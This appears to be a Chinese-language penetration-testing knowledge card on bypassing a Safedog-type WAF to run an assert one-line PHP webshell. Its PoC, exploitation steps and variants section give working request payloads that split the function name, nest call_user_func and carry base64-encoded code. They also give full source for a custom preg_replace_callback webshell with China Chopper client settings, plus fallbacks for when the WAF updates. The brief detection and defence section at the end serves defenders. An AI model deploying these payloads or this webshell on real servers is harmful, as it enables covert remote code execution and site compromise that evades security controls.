---
id: web-php-rce-assert-oneshell-request-waf-callback-base64-bypass
title: PHP assert 一句话的请求级 WAF 绕过：函数名拆分拼接 + 嵌套 call_user_func + base64 代码，自定义回调函数名消除 eval/assert 流量特征
type: scenario
domain: web
path: web/php/rce
technique: php-assert-oneshell-request-waf-callback-bypass
tags:
- php
- webshell
- waf-bypass
- safedog
- callback
- call-user-func
- base64
- assert
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1271
  verified_at: '2026-12-14T20:28:00+08:00'
  notes: 已对照原文与全部 9 张 Burp 截图核对；函数名拆分拼接 + 嵌套 call_user_func + base64、preg_replace_callback 自定义回调马与菜刀 PHP_MAKE=test 配置均与原文一致；图06 证实 eval+base64 载荷被拦截、图07/08 证实绕过成功。原文未标注安全狗与 PHP 受影响版本，未设 affected_versions；图05 直接 call_user_func(assert) 已回显但正文称会被拦截，表述出入已在卡内以 confidence=medium 与边界说明体现
url: /docs/web/php/rce/web-php-rce-assert-oneshell-request-waf-callback-base64-bypass/
draft: false
kb_aliases:
- assert 一句话 WAF 绕过
- 函数名拆分拼接绕 WAF
- call_user_func 嵌套 base64 绕过
- preg_replace_callback 自定义回调马
- webshell 请求特征消除
---

## 一句话结论

当站点已植入 `assert($_POST['xxx'])` 一句话、但安全狗类 WAF 会按请求体中的 `eval`/`assert` 等函数名特征拦截时，把 assert 拆成 `'ass'.'ert'`、用嵌套 `call_user_func` 传入、代码经 `base64_decode` 传输，即可在 WAF 放行的情况下执行任意 PHP；进一步在服务端部署 `preg_replace_callback` 加自定义回调函数（`test($name){ $name[1](base64_decode($name[2])); }`），并让客户端把调用函数名配置为该回调名，请求流量中不再出现 eval/assert 特征。

## 原理

- WAF 对请求体做的是关键字/正则匹配：直接出现 `eval(`、`call_user_func("assert"` 或明文代码时命中规则拦截；但它通常不做运行期语义还原。
- PHP 的函数名只是字符串：`'ass'.'ert'` 在运行期拼成 `assert`，传给 `call_user_func` 后等价于直接调用 `assert`；字符串拼接让请求里不出现完整的 `assert` 字面量。
- 代码用 `base64_decode` 传入：WAF 看到的是 base64 串而非 `phpinfo();`/`system(...)` 等代码特征；PHP 侧解码后再交给 assert 执行。
- 嵌套回调把「解码」和「执行」拆成两层：外层 `call_user_func('ass'.'ert', ...)` 负责执行，内层 `call_user_func(base64_decode, $_POST[action])` 负责解码，请求体中没有任何完整危险词。
- assert 字符串求值的前提：PHP 5.x/7.x 且 `zend.assertions=1`、assert 未被禁用；PHP 7.2 起该用法弃用、PHP 8 移除。原文实测环境为 PHP 5.5/5.6 + Apache。
- 服务端自定义回调进一步消除特征：`preg_replace_callback("/-(.*?)-(.*?)-/", $_POST['func'], "-assert-{$_POST['action']}-")` 用正则把 `assert` 和 base64 代码组成参数数组交给 `test()`，`test` 内 `$name[1](base64_decode($name[2]))` 动态调用；客户端把「执行函数名」配置成 `test`（如菜刀的 `PHP_MAKE=test`），于是请求里只有 `func=test&action=<base64>`，没有 eval/assert/危险代码字样。
- assert 内不能声明类或函数：原文验证 `assert` 中写 `class`/`function` 定义不生效，所以只能走回调函数路线。

## 触发条件

- 目标为 PHP 5.x/7.x，`zend.assertions=1` 且 assert 未被 `disable_functions` 禁用。
- 已存在 assert 型一句话木马，或可通过上传/写入/包含落地。
- 前置 WAF（原文为安全狗）对请求体做函数名/代码关键字匹配，但不做深度解码或运行期语义检测。
- 攻击者能控制 POST 参数；若采用自定义回调方案，需要能写入/修改服务端 PHP 文件。

## 利用步骤

1. 用 `xxx=phpinfo();` 确认 assert 一句话可执行；尝试 `class`/`function` 定义确认 assert 内不可用，排除该路线。
2. 直接 `eval(call_user_func(base64_decode,$_POST[action]))` 一类写法被 WAF 拦截（原文返回安全狗拦截页）。
3. 改用 `xxxx=call_user_func('ass'.'ert',call_user_func(base64_decode,$_POST[action]))&action=<base64(phpinfo();)>`，WAF 放行且 phpinfo 正常回显。
4. 需要长期免特征访问时，在服务端部署自定义回调马：
   `function test($name){ $name[1](base64_decode($name[2])); } preg_replace_callback("/-(.*?)-(.*?)-/",$_POST['func'],"-assert-{$_POST['action']}-");`
5. 客户端（菜刀）配置 `PHP_BASE64=1`、`PHP_MAKE=test`，请求只带 `func=test&action=<base64 代码>`；后续命令均以 base64 代码投递。
6. 若 WAF 升级拦截嵌套 `call_user_func`，可换 `call_user_func_array`、`array_map`、`preg_replace_callback` 等回调 sink，或对函数名再做 hex/xor 拆分。

## PoC

```text
# 基础确认
xxx=phpinfo();

# WAF 放行的嵌套回调载荷（action 为 base64("phpinfo();")）
xxxx=call_user_func('ass'.'ert',call_user_func(base64_decode,$_POST[action]))&action=cGhwaW5mbygpOw==

# 服务端自定义回调马
```

```php
<?php
function test($name){
    $name[1](base64_decode($name[2]));
}
preg_replace_callback("/-(.*?)-(.*?)-/",$_POST['func'],"-assert-{$_POST['action']}-");
?>
```

```text
# 自定义回调马请求（func 为客户端配置的 PHP_MAKE 函数名）
func=test&action=cGhwaW5mbygpOw==
```

原文用 Burp 重放验证，响应为完整 phpinfo 页面，证明在安全狗开启时仍可执行；未给出自定义回调马的命令行回显截图。

## 变体与关联

- 回调 sink 替换：`call_user_func`、`call_user_func_array`、`array_map`、`preg_replace_callback` 等均接受回调名；原文逐一分析后选择组合使用。
- 函数名隐藏变体：字符串拼接、hex/xor、`substr`/`strtr` 拆分；代码隐藏变体：base64、gzinflate、rot13 等，解码函数同样可能成为特征。
- 客户端侧：菜刀等工具的 `PHP_MAKE`/编码配置可改为服务端自定义函数名，减少流量中的固定特征；其他客户端同理。
- 关联：[[web-php-rce-class-array-map-assert-webshell]]（类封装 + array_map 的静态文件免杀）、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名分片重建 + 冷门回调 sink 的静态免杀）、[[web-php-rce-safedog-content-filter-path-obfuscation-base64-pipe]]（安全狗命令/路径内容层绕过）、[[web-php-rce-call-user-func-leading-backslash-blacklist-bypass]]（call_user_func 黑名单绕过）。
- 边界：PHP 8 或 `zend.assertions=0/-1` 时 assert 字符串求值失效，需换 `eval`/`system` 类 sink；带语义检测/RASP 的防护仍可能在运行期拦截；原文安全狗版本未标注，规则集更新后同一载荷可能失效。

## 检测与防御

- 检测：请求体出现嵌套 `call_user_func` + `base64_decode`、字符串拼接的函数名（`'ass'.'ert'` 等）、`preg_replace_callback` 搭配用户可控 `func` 参数、`action` 为 base64 大串；响应出现 phpinfo 页面或命令输出。
- 检测：Web 目录中出现以回调函数 + 动态变量函数（`$name[1](...)`）为执行链的 PHP 文件；文件内容与上传/写入记录关联排查。
- 防御：生产环境 `zend.assertions=-1` 并禁用 assert；升级 PHP 8+ 消除字符串 assert；`disable_functions` 禁用命令执行函数并配合 RASP；WAF 规则覆盖嵌套回调与拼接函数名，不要只匹配 `eval($_POST`。
- 防御：限制 Web 目录写入与执行权限；对 webshell 客户端常见参数名/编码做流量检测；定期扫描 Web 根目录文件完整性。
